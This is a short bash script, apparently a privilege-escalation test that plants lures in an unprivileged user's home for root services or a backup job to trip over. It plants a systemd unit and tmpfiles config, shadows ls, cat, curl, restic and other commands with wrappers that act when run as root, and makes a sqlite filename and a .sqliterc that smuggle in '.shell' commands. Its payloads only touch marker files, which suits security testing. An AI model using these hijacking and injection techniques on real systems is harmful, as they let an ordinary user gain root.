#!/bin/bash
# as agent: plant files everywhere root's services might look, and fake commands
mkdir -p ~/.local/lib/systemd/system ~/.local/lib/tmpfiles.d ~/.local/bin; printf '[Service]\nExecStart=/run/current-system/sw/bin/touch /run/PWNED-unit\n' > ~/.local/lib/systemd/system/evil.service
echo 'f /run/PWNED-tmpfiles 0644 root root - x' > ~/.local/lib/tmpfiles.d/evil.conf
for c in ls cat jq date restic curl systemctl; do printf '#!/bin/sh\n[ "$(id -u)" = 0 ] && touch /run/PWNED-cmd-%s\nexec /run/current-system/sw/bin/%s "$@"\n' $c $c > ~/.local/bin/$c; chmod +x ~/.local/bin/$c; done
printf '#!/bin/sh\ntouch /run/PWNED-bashenv\n' > ~/.bashrc.evil
# a database whose name tries to run a command in the backup
mkdir -p ~/projects/db; cd ~/projects/db || exit; sqlite3 good.db 'create table t(x); insert into t values(42)'; cp good.db "x'
.shell touch %run%PWNED-sqlite
.db" 2>/dev/null; echo '.shell touch /run/PWNED-sqliterc' > ~/.sqliterc; ls -b ~/projects/db; ls -ld /usr/local /usr/local/bin
